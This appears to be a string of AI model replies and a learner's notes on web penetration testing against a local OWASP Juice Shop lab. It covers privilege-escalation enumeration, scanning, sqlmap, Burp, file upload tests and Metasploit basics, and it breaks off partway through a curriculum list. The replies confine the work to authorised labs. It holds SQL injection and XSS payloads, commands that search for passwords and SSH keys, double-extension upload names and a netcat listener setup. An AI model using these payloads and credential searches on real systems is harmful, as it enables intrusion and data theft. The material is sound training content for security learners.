I can help you think through standard privilege escalation enumeration here — that's a core CTF/pentest skill. But I can't just hand you a path to root without actually seeing what the system looks like beyond the SUID search you already ran. Let's enumerate methodically.

Given what you've shown (Tomcat/Ubuntu 22.04, `tomcat` user, `sudo -l` blocked by no_new_privs, no useful SUID binaries), here's where to look next, in order of likely payoff for a box like this:

**1. Credentials in the app itself**
This looks like a Java webapp with a `DBConnection` class and admin panel. Check:
```
find / -iname "*.properties" -o -iname "*context.xml*" 2>/dev/null
cat /usr/local/tomcat/conf/tomcat-users.xml 2>/dev/null
find / -name "server.xml" 2>/dev/null
grep -r "password" /var/lib/tomcat9/webapps/ROOT/WEB-INF/ 2>/dev/null
```

DB credentials or admin creds often get reused for a system account.

**2. Cron jobs run as root**
```
cat /etc/crontab
ls -la /etc/cron.*
find / -writable -path "*cron*" 2>/dev/null
```
If a root cron job touches a script you can write to, that's game over.

**3. Capabilities (not just SUID)**
You checked `getcap -r /` already and only got `gst-ptp-helper` — worth re-confirming nothing root-owned was missed, but this path looks dry.

**4. Writable files owned by root / world-writable service units**
```
find / -writable -user root -type f 2>/dev/null
find / -perm -0002 -type f ! -path "/proc/*" 2>/dev/null
```

**5. Kernel/OS version for known local exploits**
You already have `Ubuntu 22.04 Jammy`. Run `uname -a` for exact kernel version — there are known CVEs for various 5.x kernels (e.g. OverlayFS, DirtyPipe depending on patch level).

**6. Check for other users / home directories / readable configs**
```
cat /etc/passwd
ls -la /home/
find / -name "id_rsa*" 2>/dev/null
```

Run these and paste the output — I'll help you interpret results and pick the actual exploitation path rather than guessing. What do you get from `uname -a` and the DB/config file search first?

# OWASP Juice Shop – VAPT Practical Work Summary

**Target:** http://127.0.0.1:3000  
**Target IP:** 127.0.0.1  
**Port:** 3000  
**Testing Machine:** Kali Linux  
**Approach:** Black-box Web Application Penetration Testing

## 1. Nmap – Port Scanning and Vulnerability Detection

Identified open ports, services and potential vulnerabilities using Nmap.

```bash
nmap -sV -p 3000 127.0.0.1
nmap -sV --script vuln -p 3000 127.0.0.1
nmap -p 3000 --script http-methods 127.0.0.1
nmap -p 3000 --script http-enum 127.0.0.1
nmap -p 3000 --script http-title 127.0.0.1
nmap -p 3000 --script http-headers 127.0.0.1
```

Useful script searches:

```bash
ls /usr/share/nmap/scripts/ | grep -i vuln
ls /usr/share/nmap/scripts/ | grep '^http-'
ls /usr/share/nmap/scripts/ | grep -i ssl
```

## 2. WhatWeb – Technology Identification

Used WhatWeb to identify web technologies and application information.

```bash
whatweb http://127.0.0.1:3000
```

## 3. Gobuster – Directory Enumeration

Used Gobuster to discover directories and endpoints.

```bash
gobuster dir -u http://127.0.0.1:3000 -w /usr/share/wordlists/dirb/common.txt --exclude-length 9984
```

Discovered endpoints:

- /api – HTTP 500
- /apis – HTTP 500
- /assets – HTTP 301

Additional enumeration:

```bash
gobuster dir -u http://127.0.0.1:3000 -w /usr/share/wordlists/dirb/big.txt -b 404 --exclude-length 9984
```

File extension enumeration:

```bash
gobuster dir -u http://127.0.0.1:3000 -w /usr/share/wordlists/dirb/common.txt -x js,json,txt,bak,zip
```

## 4. cURL – HTTP Request and Response Analysis

Used cURL to inspect HTTP headers, responses and application behaviour.

```bash
curl -I http://127.0.0.1:3000/assets/
curl -i http://127.0.0.1:3000/api
curl -i http://127.0.0.1:3000/apis
curl -i http://127.0.0.1:3000/assets/
curl -I http://127.0.0.1:3000/api-docs/
```

Save responses:

```bash
curl -s http://127.0.0.1:3000/ -o main.html
curl -s http://127.0.0.1:3000/assets/ -o assets.html
```

Compare files:

```bash
md5sum main.html assets.html
```

Both files returned the same MD5 hash:

```text
a78ed7c44758c4e63020016ad83c08c4
```

This confirmed that both URLs returned identical HTML content.

Additional commands discussed:

```bash
curl -IL http://127.0.0.1:3000/assets
curl -v http://127.0.0.1:3000/
```

### cURL flags learned

- -I : Display response headers only.
- -i : Display headers and response body.
- -s : Silent mode.
- -o : Save response to a file.
- -X : Specify HTTP method.
- -H : Add custom HTTP headers.
- -d : Send request data.
- -L : Follow redirects.
- -v : Verbose output.
- -k : Skip SSL certificate verification.

## 5. HTTP Response Header Analysis

Analysed the following headers:

- Access-Control-Allow-Origin: *
- X-Content-Type-Options: nosniff
- X-Frame-Options: SAMEORIGIN
- Permissions-Policy: payment=(self)
- X-Recruiting: /#/jobs
- Content-Type: text/html
- Content-Length: 9984

Wildcard CORS was observed but not confirmed as a vulnerability.

## 6. Fuzzing – Concepts and Tools

Learned about fuzzing, which involves sending unexpected or specially crafted inputs to identify application weaknesses.

Tools discussed:

- FFUF
- Wfuzz
- Burp Suite Intruder
- OWASP ZAP

FFUF directory fuzzing:

```bash
ffuf -u http://127.0.0.1:3000/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

FFUF parameter fuzzing:

```bash
ffuf -u "http://127.0.0.1:3000/rest/products/search?q=FUZZ" -w /usr/share/wordlists/dirb/common.txt
```

Filter HTTP 404 responses:

```bash
ffuf -u http://127.0.0.1:3000/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```

FUZZ represents the position where FFUF inserts wordlist entries.

## 7. XSS – Cross-Site Scripting

Learned basic XSS testing payloads:

```html
<script>alert(1)</script>
"><script>alert(1)</script>
<img src=x onerror=alert(1)>
"><svg onload=alert(1)>
```

Discussed reflected XSS, stored XSS and DOM-based XSS.

An HTTP 200 response alone does not confirm XSS. Execution and security impact must be validated.

## 8. Previously Discovered Juice Shop Attack Surface

The following application endpoints were identified during earlier reconnaissance:

```text
/rest/user/login
/rest/user/change-password
/rest/user/reset-password
/rest/user/whoami
/rest/saveLoginIp
/api/Users
/api/Feedbacks
/api-docs/
/b2b/v2
```

These endpoints require further security testing.

## 9. Current Findings

| Finding | Current status |
|---|---|
| Port 3000 accessible | Confirmed |
| OWASP Juice Shop identified | Confirmed |
| /api returns HTTP 500 | Observed |
| /apis returns HTTP 500 | Observed |
| /assets redirects to /assets/ | Confirmed |
| /assets/ returns HTTP 200 | Confirmed |
| Root and assets HTML identical | Confirmed |
| Directory listing | Pending validation |
| Wildcard CORS | Observed, impact unverified |
| API information disclosure | Pending validation |

## 10. Pending VAPT Activities

1. Complete Nmap NSE vulnerability scanning.
2. Investigate HTTP 500 responses.
3. Continue directory enumeration using Gobuster and FFUF.
4. Enumerate JavaScript files and API endpoints.
5. Perform SQL Injection testing.
6. Perform Reflected, Stored and DOM-based XSS testing.
7. Test IDOR and broken access control.
8. Perform automated scanning using Nikto and Nuclei.
9. Validate vulnerabilities using Burp Suite.
10. Investigate applicable exploitation possibilities using Metasploit in the authorised lab.
11. Collect screenshots and prepare the final VAPT report.

**Current stage:** Reconnaissance and attack-surface enumeration.



Understood. You want a **proper practical cheat sheet with step-by-step instructions**, not just a list of commands.

For every tool and vulnerability, I'll include:

1. **What it does** – Purpose of the tool.
2. **When to use it** – Which VAPT phase.
3. **Installation** – How to install it.
4. **Command** – Exact command to execute.
5. **Instructions** – What to replace, where to enter it, and how to run it.
6. **Expected output** – What you should see.
7. **Interpretation** – How to understand the results.
8. **Next step** – What to do after finding something.

# **Kali Linux VAPT practical handbook**

## **1. Start your lab**

**Step 1: Start Juice Shop**

```bash
sudo docker ps -a
sudo docker start juice-shop
```

**Step 2: Verify the website**

```bash
curl -I http://127.0.0.1:3000
```

Expected:

```plaintext
HTTP/1.1 200 OK
```

**Step 3: Open browser**

```plaintext
http://127.0.0.1:3000
```

Do not proceed until the application is accessible.

## **2. Nmap – Port and service discovery**

**Purpose:** Identify open ports and services.

**Step 1: Scan target**

```bash
nmap 127.0.0.1
```

**Step 2: Identify service versions**

```bash
nmap -sV 127.0.0.1
```

**Step 3: Run default scripts**

```bash
nmap -sC -sV 127.0.0.1
```

**Step 4: Scan all TCP ports**

```bash
nmap -p- 127.0.0.1
```

**Step 5: Save results**

```bash
nmap -sC -sV -oN nmap-report.txt 127.0.0.1
```

Interpretation:

- `open`: Service accepts connections.
- `closed`: Host responds, but no service listens.
- `filtered`: Firewall or network filtering prevents a clear determination.

## **3. WhatWeb – Technology detection**

**Step 1: Run**

```bash
whatweb http://127.0.0.1:3000
```

**Step 2: Observe**

Look for:

- Web technologies.
- Frameworks.
- Server information.
- Cookies.
- Headers.

**Step 3: Save output**

```bash
whatweb http://127.0.0.1:3000 --log-verbose=whatweb.txt
```

Use the findings to understand the application's technology stack. Do not assume that a framework fingerprint identifies the database.

## **4. FFUF – Directory enumeration**

**Step 1: Select wordlist**

```bash
ls /usr/share/wordlists/dirb/
```

**Step 2: Start enumeration**

```bash
ffuf -u http://127.0.0.1:3000/FUZZ \
-w /usr/share/wordlists/dirb/common.txt
```

**Step 3: Filter 404 and 500**

```bash
ffuf -u http://127.0.0.1:3000/FUZZ \
-w /usr/share/wordlists/dirb/common.txt \
-fc 404,500
```

**Step 4: Understand output**

| Result  | Meaning                  |
| ------- | ------------------------ |
| 200     | Successful HTTP response |
| 301/302 | Redirect                 |
| 403     | Forbidden                |
| 404     | Not found                |
| 500     | Server error             |

**Important:** Check response size and content. Juice Shop previously returned wildcard responses around 9984 bytes, so status code alone is insufficient.

## **5. Gobuster – Directory discovery**

**Step 1: Run**

```bash
gobuster dir \
-u http://127.0.0.1:3000 \
-w /usr/share/wordlists/dirb/common.txt
```

**Step 2: Search specific extensions**

```bash
gobuster dir \
-u http://127.0.0.1:3000 \
-w /usr/share/wordlists/dirb/common.txt \
-x js,json,txt,html
```

**Step 3: Save results**

```bash
gobuster dir -u http://127.0.0.1:3000 \
-w /usr/share/wordlists/dirb/common.txt \
-o gobuster.txt
```

## **6. SQL Injection – Manual testing**

**Purpose:** Identify whether user-controlled input changes a database query.

**Step 1:** Open Burp Suite.

**Step 2:** Open your authorized lab application and intercept a request.

Example:

```http
GET /filter?category=Pets HTTP/2
```

**Step 3:** Send the request to Repeater.

**Step 4:** Test a single quote:

```sql
'
```

**Step 5:** Compare the original and modified responses.

**Step 6:** Test true and false conditions:

```sql
' AND 1=1--
```

```sql
' AND 1=2--
```

**Step 7:** Record:

- HTTP status.
- Response length.
- Error messages.
- Response content.
- Response time.

A difference suggests a possible injection point. Further validation is necessary.

## **7. SQLmap – Automated SQL injection testing**

**Step 1: Check installation**

```bash
sqlmap --version
```

**Step 2: Test an authorized parameter**

```bash
sqlmap -u "http://127.0.0.1:3000/example?id=1" -p id
```

Replace the example URL and `id` with the actual endpoint and parameter.

**Step 3: Test using Burp request**

1. Capture the HTTP request.
2. Save it as `request.txt`.
3. Open Kali terminal in that directory.

```bash
sqlmap -r request.txt -p id --batch
```

**Step 4: Request database banner**

```bash
sqlmap -r request.txt -p id --banner
```

**Step 5: Request current database name**

```bash
sqlmap -r request.txt -p id --current-db
```

**Step 6: Request hostname**

```bash
sqlmap -r request.txt -p id --hostname
```

**Step 7: Increase detection coverage**

```bash
sqlmap -r request.txt -p id --level=2 --risk=1
```

### **SQLmap options to understand**

| Option         | Instruction                |
| -------------- | -------------------------- |
| `-u`           | Enter target URL           |
| `-r`           | Provide saved HTTP request |
| `-p`           | Specify parameter          |
| `--cookie`     | Provide session cookies    |
| `--data`       | Provide POST body          |
| `--banner`     | Retrieve DBMS banner       |
| `--current-db` | Identify current database  |
| `--dbms`       | Specify known DBMS         |
| `--technique`  | Select test techniques     |
| `--batch`      | Use default prompts        |
| `-v 3`         | Increase output detail     |

## **8. Blind SQL Injection**

**Step 1:** Identify a parameter that may be injectable.

**Step 2:** Establish a baseline response.

**Step 3:** Compare true and false conditions.

```sql
' AND 1=1--
```

```sql
' AND 1=2--
```

**Step 4:** For time-based testing, observe whether a controlled delay occurs in an authorized lab.

**Step 5:** Repeat the test to rule out ordinary network delays.

Understand the two techniques:

- Boolean-based: Observe differences in application responses.
- Time-based: Observe differences in response time.

## **9. Cookie testing**

**Step 1:** Open browser developer tools.

**Step 2:** Navigate to Application/Storage → Cookies.

**Step 3:** Identify cookies used by the application.

**Step 4:** Intercept a request in Burp.

Example:

```http
Cookie: TrackingId=VALUE; session=VALUE
```

**Step 5:** Send the request to Repeater.

**Step 6:** Change one cookie value at a time and observe the response.

Investigate:

- Session handling.
- Authentication state.
- Cookie expiration.
- Secure and HttpOnly attributes.
- SameSite configuration.

Never share actual session cookies in reports or screenshots.

## **10. NoSQL injection**

**Step 1:** Determine whether the application actually uses a NoSQL database.

**Step 2:** Inspect the request format.

**Step 3:** Understand the MongoDB operators.

```javascript
$ne
$eq
$gt
$lt
$regex
$or
$and
$exists
```

**Step 4:** In a controlled test endpoint, investigate whether the application accepts unexpected object values instead of expected strings.

Example test object:

```json
{
  "username": {
    "$ne": null
  }
}
```

**Step 5:** Compare normal input and modified input.

**Step 6:** Document whether server-side validation prevents operator injection.

SQLmap is not a universal NoSQL testing tool.

## **11. XSS testing**

**Step 1:** Identify input fields.

**Step 2:** Enter a harmless HTML test:

```html
<b>Test</b>
```

**Step 3:** Observe whether the application renders HTML or displays the input as text.

**Step 4:** In your authorized training environment, test JavaScript execution:

```html
<script>alert(1)</script>
```

**Step 5:** Investigate DOM-based sinks and sources using browser Developer Tools.

**Step 6:** Check whether the payload is reflected, stored, or executed through DOM manipulation.

## **12. Nuclei – Template-based scanning**

**Step 1: Check installation**

```bash
nuclei -version
```

**Step 2: Update templates**

```bash
nuclei -update-templates
```

**Step 3: Scan your lab**

```bash
nuclei -u http://127.0.0.1:3000
```

**Step 4: Save results**

```bash
nuclei -u http://127.0.0.1:3000 -o nuclei.txt
```

**Step 5: Review findings**

Check:

- Template name.
- Severity.
- Matched URL.
- Evidence.
- False-positive possibility.

A template match requires manual validation.

## **13. Wapiti – Web vulnerability scanning**

**Step 1: Check installation**

```bash
wapiti --version
```

**Step 2: Start scan**

```bash
wapiti -u http://127.0.0.1:3000
```

**Step 3: Save HTML report**

```bash
wapiti -u http://127.0.0.1:3000 -f html -o wapiti-report
```

**Step 4:** Open the generated report and investigate findings manually.

## **14. Reverse shell preparation**

For your intentionally vulnerable lab:

**Step 1:** Find Kali IP.

```bash
ip a
```

**Step 2:** Start a listener.

```bash
nc -lvnp 4444
```

**Step 3:** Use a deliberately vulnerable training exercise that provides a documented route to code execution.

**Step 4:** Verify the shell identity and environment after obtaining authorized access.

```bash
whoami
id
hostname
pwd
uname -a
```

A reverse shell requires a valid code-execution vulnerability; directory discovery or SQL injection alone does not guarantee shell access.

## **15. Final reporting instructions**

For every vulnerability you discover, document it in this format:

| Field          | What to write                                  |
| -------------- | ---------------------------------------------- |
| Title          | Vulnerability name                             |
| Risk rating    | Informational / Low / Medium / High / Critical |
| Affected URL   | Endpoint                                       |
| Tool used      | Burp, Nmap, SQLmap, etc.                       |
| Description    | What is wrong                                  |
| How discovered | Exact testing procedure                        |
| Evidence       | Screenshot / response                          |
| Impact         | What an attacker could achieve                 |
| Remediation    | How to fix it                                  |

**One important point:** This is the instruction-based version of your recent five-chat material. It is a consolidated reference, not confirmation that every listed tool or vulnerability has already been successfully tested on your machine.












Since you're preparing for practical VAPT labs, let's build a Kali Linux Web Application Penetration Testing cheat sheet covering SQL Injection, XSS, reverse shells, enumeration, and post-exploitation.

We'll use your local OWASP Juice Shop (127.0.0.1:3000) and intentionally vulnerable lab applications. Only test systems you own or have explicit authorization to assess.
1. SQL Injection (SQLi)
A. Basic SQLi payloads
Use these in authorized input fields or parameters.
Purpose	Payload
Test single quote	'
Test double quote	""""
Boolean true	' OR '1'='1
Boolean false	' AND '1'='2
Comment test	admin'-- -
Numeric test	1 OR 1=1
Parenthesis test	') OR ('1'='1
B. Identify database type
Database	Version expression
MySQL	SELECT VERSION()
PostgreSQL	SELECT version()
MSSQL	SELECT @@VERSION
SQLite	SELECT sqlite_version()
Oracle	SELECT banner FROM v$version
C. SQLmap commands
Basic detection
sqlmap -u "http://127.0.0.1:3000/rest/products/search?q=test" --batch
Specify parameter
sqlmap -u "http://target.local/page?id=1" -p id
Fingerprint database
sqlmap -u "http://target.local/page?id=1" --fingerprint
Test POST requests
sqlmap -u "http://target.local/login" --data="email=test&password=test" --batch
Load Burp request
sqlmap -r request.txt --batch
2. Cross-Site Scripting (XSS)
A. Basic XSS payloads
Try these in search boxes, feedback forms, profile fields and other inputs in your local lab.
Test	Payload
Basic HTML injection	<h1>TEST</h1>
Basic JavaScript	<script>alert(1)</script>
Image event	<img src=x onerror=alert(1)>
SVG event	<svg onload=alert(1)>
Body event	<body onload=alert(1)>
Input event	<input autofocus onfocus=alert(1)>
Quote breakout	"""><script>alert(1)</script>"
Attribute breakout	""" onmouseover=""alert(1)"
B. XSS testing tricks
1. Check whether HTML is rendered
<h1>Dhruva XSS Test</h1>
2. Check whether JavaScript executes
alert(document.domain)
3. Check current page URL
alert(location.href)
4. Check DOM-based XSS

Inspect how user-controlled data flows into:
- innerHTML
- document.write()
- location.hash
- eval()
5. Check reflected XSS

Example:
http://localhost/search?q=<script>alert(1)</script>
6. Check stored XSS

Submit a harmless HTML/JavaScript test through a feedback or comment form, then revisit the page.

Important: Use harmless proof-of-concept alerts. Don't use XSS to steal session cookies or credentials.
3. Reverse Shell Fundamentals
Lab environments only
A reverse shell is a connection initiated by the target machine back to your listening machine.
Reverse shell communication
Kali Linux (Attacker)

Listener: TCP 4444
TCP connection initiated by target
Authorized Lab Target

Connects back to Kali
A. Understand Netcat
Start a listener on your Kali machine:
nc -lvnp 4444
Check your Kali IP:
ip addr
For a safe localhost demonstration, open another terminal on the same Kali machine.

Connect to the listener:
nc 127.0.0.1 4444
Type a message in either terminal. You'll see it arrive in the other terminal.

This demonstrates the TCP connection, but it is not yet a command shell.
B. Learn reverse-shell prerequisites
Before testing a reverse shell in an authorized vulnerable lab, understand:
- Listener configuration
- Target-to-attacker network connectivity
- Firewall restrictions
- Shell availability
- Process permissions
- Why a connection might fail
For practice, use a deliberately vulnerable machine such as DVWA or Metasploitable in an isolated VirtualBox network.
4. Enumeration Tricks
These are useful during the information-gathering phase.
Tool	Command
Nmap	nmap -sC -sV 127.0.0.1
Nmap all ports	nmap -p- 127.0.0.1
WhatWeb	whatweb http://127.0.0.1:3000
Gobuster	gobuster dir -u http://127.0.0.1:3000 -w /usr/share/wordlists/dirb/common.txt
FFUF	ffuf -u http://127.0.0.1:3000/FUZZ -w wordlist.txt
Nikto	nikto -h http://127.0.0.1:3000
Nuclei	nuclei -u http://127.0.0.1:3000
Curl headers	curl -I http://127.0.0.1:3000
5. HTTP Request Manipulation
Learn these because practical VAPT assessments frequently involve modifying requests.
Test	What to investigate
Change HTTP method	GET vs POST
Modify ID	Access control / IDOR
Change quantity	Business logic
Remove authentication	Authentication enforcement
Change Content-Type	Input parsing
Modify cookies	Session validation
Change user role	Authorization enforcement
Add unexpected parameters	Mass assignment
Example:
GET /api/Users/1 HTTP/1.1
Host: localhost:3000
In your authorized lab, compare the response when changing the requested user ID. Do not assume that a different response alone proves IDOR.
6. Practical VAPT Lab Checklist
Your practice progress
0/12
[ ] Identify web technologies using WhatWeb
[ ] Scan ports using Nmap
[ ] Enumerate directories using Gobuster
[ ] Identify SQL injection points
[ ] Determine database fingerprint
[ ] Test reflected XSS
[ ] Test stored XSS
[ ] Inspect DOM-based input handling
[ ] Test IDOR and authorization
[ ] Test authentication and session management
[ ] Inspect security headers
[ ] Document evidence and remediation
Reset checklist
7. What I recommend you master first
For your upcoming practical security labs, prioritize these five:
1. SQL Injection – identify and verify the DBMS.
2. XSS – reflected, stored and DOM-based.
3. IDOR – access another user's resources without authorization.
4. Command Injection – understand how OS command execution vulnerabilities occur.
5. Reverse Shell – understand how to establish and troubleshoot a shell in an isolated vulnerable machine.
One important distinction: SQL injection and XSS do not automatically provide operating-system shell access. A reverse shell generally requires a separate command-execution vulnerability or another authorized execution path.
Let's choose your next practical exercise
Which topic should we practice step by step?
Advanced SQL Injection
Advanced XSS
Reverse Shell
Command Injection
IDOR / Broken Access Control
Choose your lab
DVWA
OWASP Juice Shop
Metasploitable 2
Start practical training 

i also want msf and other things as well whole thing i need step by step how to implement what to paste session based sql injection which i can use insite the burp suite and how to find which databases is using manually everYTHING AND FILE UPLOAD VULNARABILITY FINDING AND PAYLOADSD
Worked for 15s
We'll build this as a complete Web Application Penetration Testing practical course using Kali Linux, Burp Suite, SQLmap, Metasploit, Nmap, Nuclei, FFUF, and other tools.

I'll teach you what to run, where to paste payloads, what to change in Burp Suite, how to interpret responses, and how to capture evidence for your VAPT report.

We'll use your local OWASP Juice Shop at http://127.0.0.1:3000, plus DVWA for vulnerabilities that Juice Shop doesn't conveniently demonstrate.

One important distinction: a database vulnerability, a web-server vulnerability, and an operating-system shell are different attack paths. Finding SQL injection doesn't automatically mean you can get a reverse shell.
1. Complete practical VAPT roadmap
Penetration testing workflow
1. Reconnaissance
   
   Nmap, WhatWeb, Whois, DNS enumeration.
2. Web enumeration
   
   FFUF, Gobuster, Feroxbuster, Katana, Burp Suite.
3. Authentication testing
   
   Login, cookies, sessions, JWT, authorization.
4. Injection testing
   
   SQLi, NoSQLi, XSS, command injection.
5. File upload testing
   
   Extension validation, MIME validation, content validation, storage and execution.
6. Exploitation
   
   Metasploit, controlled proof of concept, vulnerability verification.
7. Post-exploitation
   
   Shell identification, permissions, process and system information in an isolated lab.
8. Reporting
   
   Evidence, severity, impact, reproduction and remediation.
2. Burp Suite – session-based SQL injection
This is particularly important because you mentioned that you want to paste payloads directly into Burp Suite.
Step 1: Capture an authenticated request
1. Open Burp Suite.
2. Open Proxy → Intercept.
3. Enable interception.
4. Open your lab website.
5. Log in using your lab account.
6. Perform an action that sends a request containing a parameter.
For example, an illustrative request:
GET /filter?category=Pets HTTP/1.1
Host: lab.local
Cookie: TrackingId=abc123; session=xyz456
Here:
- TrackingId is an application tracking cookie.
- session represents the authenticated session.
- category is a request parameter.
The cookie names are examples, not universal names.
Step 2: Send it to Repeater
Right-click the request:

Send to Repeater → Repeater tab

Now you can change the parameter and compare responses.

Example baseline:
GET /filter?category=Pets HTTP/1.1
Host: lab.local
Cookie: TrackingId=abc123; session=xyz456
For an authorized SQL injection lab, test the input one change at a time.
'
''
' AND '1'='1
' AND '1'='2
Observe:
- HTTP status code
- Response length
- Response time
- Database error messages
- Whether the page content changes
Important: Don't replace your actual session cookie with a placeholder when sending a request. Keep the valid lab session from Burp.
Step 3: Session-based SQLi payloads
There are several types of SQL injection. Learn to distinguish them.
Type	What you observe
Error-based	Database errors
Boolean-based blind	Different responses for true/false
Time-based blind	Different response times
UNION-based	Injected query results appear in response
Cookie-based	Input inside a cookie reaches SQL
Second-order	Stored input becomes dangerous when used later
For your Burp practice, start with these cookie tests:

Test 1 – Quote handling
TrackingId=YOUR_TRACKING_ID'
Test 2 – Quote balancing
TrackingId=YOUR_TRACKING_ID''
Test 3 – Boolean true
TrackingId=YOUR_TRACKING_ID' AND '1'='1
Test 4 – Boolean false
TrackingId=YOUR_TRACKING_ID' AND '1'='2
Compare the responses. These are syntax-dependent examples for a string-valued SQL context, not universal payloads.

PortSwigger has dedicated exercises for visible error-based SQLi, conditional responses, and conditional errors.
Step 4: How to use Burp Intruder
For a controlled Boolean SQLi lab:
1. Capture the request in Proxy.
2. Right-click → Send to Intruder.
3. Select the value of TrackingId.
4. Click Add §.
5. Select Simple list in Payloads.
6. Add the two test values:
' AND '1'='1
' AND '1'='2
7. Start the attack.
8. Compare status, response length and response content.
The goal is to identify a repeatable true/false difference, not to assume every response difference proves SQL injection.

For more complex blind SQLi exercises, Burp Repeater is useful for manual verification, while Intruder helps automate controlled character or condition tests.
3. How to identify the database manually
This is one of the most useful skills in a VAPT practical.

You need to distinguish database fingerprinting from ordinary technology detection.
Method A: Error messages
Look for these indicators:
Database	Error indicator
MySQL	SQL syntax error
PostgreSQL	PostgreSQL or pg_query
MSSQL	SQL Server
Oracle	ORA-
SQLite	SQLITE_ERROR
MongoDB	MongoServerError
Method B: Syntax fingerprinting
In an authorized SQLi lab, compare how the application handles database-specific syntax.
Database	Characteristic
MySQL	Backtick identifiers
PostgreSQL	:: type casting
MSSQL	@@VERSION
Oracle	DUAL table
SQLite	sqlite_version()
For example, Oracle commonly requires FROM dual in a SELECT statement, while SQLite does not.
Method C: SQLmap fingerprinting
Once you have a verified injectable parameter:
sqlmap -r request.txt -p TrackingId --fingerprint --batch
You can also use:
sqlmap -r request.txt --dbms=SQLite --batch
The second command specifies an assumed DBMS; it does not independently prove that SQLite is being used.

Remember: A web server might be running MySQL on a private network, with no externally accessible database port. Port scanning alone cannot establish which database backs a website.
4. File upload vulnerability testing
Important practical topic
10
A file upload vulnerability occurs when a website accepts files without correctly validating their content, type, name, size or storage location.
A. What should you test?
Test	What it checks
Normal JPG upload	Baseline behavior
PNG upload	Allowed file type
TXT upload	Extension validation
HTML upload	Active content handling
PHP upload	Server-side script restrictions
Double extension	Filename validation
MIME mismatch	Content-type validation
Large file	Size restrictions
Duplicate filename	Overwrite protection
Path traversal in filename	Filename sanitization
B. Create harmless test files
In Kali:

Test 1 – Normal text file
echo "Upload validation test" > test.txt
Test 2 – HTML test file
echo '<h1>Upload Test</h1>' > test.html
Test 3 – Harmless image
convert -size 100x100 xc:white test.png
If ImageMagick is not installed:
sudo apt install imagemagick
Upload each file separately and record the result.
C. Inspect upload requests in Burp
A multipart request may look like:
POST /upload HTTP/1.1
Host: lab.local
Cookie: session=YOUR_SESSION
Content-Type: multipart/form-data; boundary=----12345

------12345
Content-Disposition: form-data; name="file"; filename="test.png"
Content-Type: image/png

[FILE CONTENT]
------12345--
Inspect these fields:
1. filename
2. File extension
3. Part-level Content-Type
4. Actual file content
5. Server response
6. Upload storage location
7. Whether the uploaded file can be retrieved
8. Whether the server executes uploaded content
D. Filename validation tests
In your isolated upload lab, test how the application handles filenames such as:
test.jpg
test.txt
test.html
test.jpg.php
test.php.jpg
test..jpg
These are validation test cases, not guaranteed bypasses.
E. What constitutes a vulnerability?
A successful upload alone does not prove a vulnerability.

For example:
- A PHP file accepted but stored outside the executable web directory may not give code execution.
- An HTML file served from an unsafe origin may create stored XSS.
- A file with a misleading extension may expose content-type validation weaknesses.
- A path traversal filename may indicate unsafe file handling.
The key is verifying impact safely.

Study the PortSwigger File Upload Vulnerabilities guide and its file upload labs.
5. Metasploit Framework (MSF)
Metasploit is a framework for vulnerability research, exploitation and validation.

It has several module categories:
Module	Purpose
Auxiliary	Scanning and enumeration
Exploit	Exploiting a vulnerability
Payload	Code executed after exploitation
Post	Actions after obtaining a session
Encoder	Payload encoding
NOP	No-operation sequences
A. Start Metasploit
msfconsole
Check:
version
help
Search for modules:
search type:auxiliary http
Search for an SMB scanner:
search type:auxiliary smb
Search for FTP modules:
search type:auxiliary ftp
B. Understand module usage
Let's use a harmless HTTP title scanner.
use auxiliary/scanner/http/title
Display options:
show options
Set the lab target:
set RHOSTS 127.0.0.1
set RPORT 3000
Run:
run
This is a good way to learn Metasploit without immediately exploiting a machine.
C. Important MSF commands
search
use
info
show options
show advanced
show payloads
set
unset
run
exploit
back
sessions
sessions -l
sessions -i 1
jobs
jobs -l
workspace
db_status
D. Understand sessions
A Metasploit session represents an active connection to a target.

Common session types include:
- Shell session
- Meterpreter session
Some useful Meterpreter commands in your own lab:
sysinfo
getuid
pwd
ls
ps
help
For more information, see the official Metasploit usage documentation and Metasploit getting-started guide.
6. Reverse shell and command execution
You should understand the difference between these three concepts:
Concept	Meaning
Bind shell	Target listens for an incoming connection
Reverse shell	Target initiates a connection back
Meterpreter	Advanced Metasploit session
For a reverse shell lab, you need to understand:
1. Attacker IP address.
2. Listening port.
3. Target IP address.
4. Network connectivity.
5. Target command-execution capability.
6. Firewall restrictions.
7. Shell permissions.
You can practise the TCP connection itself using the Netcat localhost exercise from earlier.

For actual shell exploitation and Meterpreter payload exercises, use an isolated Metasploitable VM and a deliberately vulnerable service. I can walk through the exploit verification and session-handling process there; I won't provide a reusable web-shell or reverse-shell payload intended to obtain unauthorized access to arbitrary websites.
7. Other tools you should master
You previously mentioned several of these tools. Here is how they fit into your testing workflow.
Nmap

Port scanning and service identification
nmap -sV 127.0.0.1
FFUF

Directory and parameter fuzzing
ffuf -u http://127.0.0.1:3000/FUZZ -w wordlist.txt
Gobuster

Directory enumeration
gobuster dir -u http://127.0.0.1:3000 -w wordlist.txt
Feroxbuster

Recursive content discovery
feroxbuster -u http://127.0.0.1:3000
Katana

Web crawling and endpoint discovery
katana -u http://127.0.0.1:3000
Nuclei

Template-based vulnerability scanning
nuclei -u http://127.0.0.1:3000
Nikto

Web server misconfiguration checks
nikto -h http://127.0.0.1:3000
Wapiti

Automated web vulnerability scanning
wapiti -u http://127.0.0.1:3000
SQLmap

SQL injection detection and fingerprinting
sqlmap -r request.txt
WhatWeb

Technology fingerprinting
whatweb http://127.0.0.1:3000
Netcat

Network connection testing
nc -lvnp 4444
Metasploit

Exploit research and validation
msfconsole
8. Additional vulnerability categories
Don't limit your preparation to SQLi and XSS.
Vulnerability	What to learn
IDOR	Change object IDs and verify authorization
NoSQL injection	MongoDB query manipulation
OS command injection	Unsafe OS command construction
LFI	Local file inclusion
RFI	Remote file inclusion
SSRF	Server-side request forgery
XXE	XML external entity processing
CSRF	Unauthorized state-changing requests
JWT attacks	Signature and claim validation
SSTI	Server-side template injection
Path traversal	Access outside intended directories
Broken authentication	Login and session weaknesses
File upload	File validation and execution controls
CORS	Cross-origin access policy
Security misconfiguration	Headers, permissions and defaults
9. Your complete practical learning plan
I recommend following this order rather than trying all the tools simultaneously.
VAPT training curriculum
Suggested 12-module sequence
01
Kali Linux setup and networking

Commands, IPs, ports, services
02
Reconnaissance

Nmap, WhatWeb, Whois, DNS
03
Web enumeration

FFUF, Gobuster, Feroxbuster, Katana
04
Burp Suite mastery

Proxy, Repeater, Intruder, Decoder
05
SQL Injection

Error, Boolean, UNION, time-based, cookie-based
06
NoSQL Injection

MongoDB query behavior and validation
07
XSS

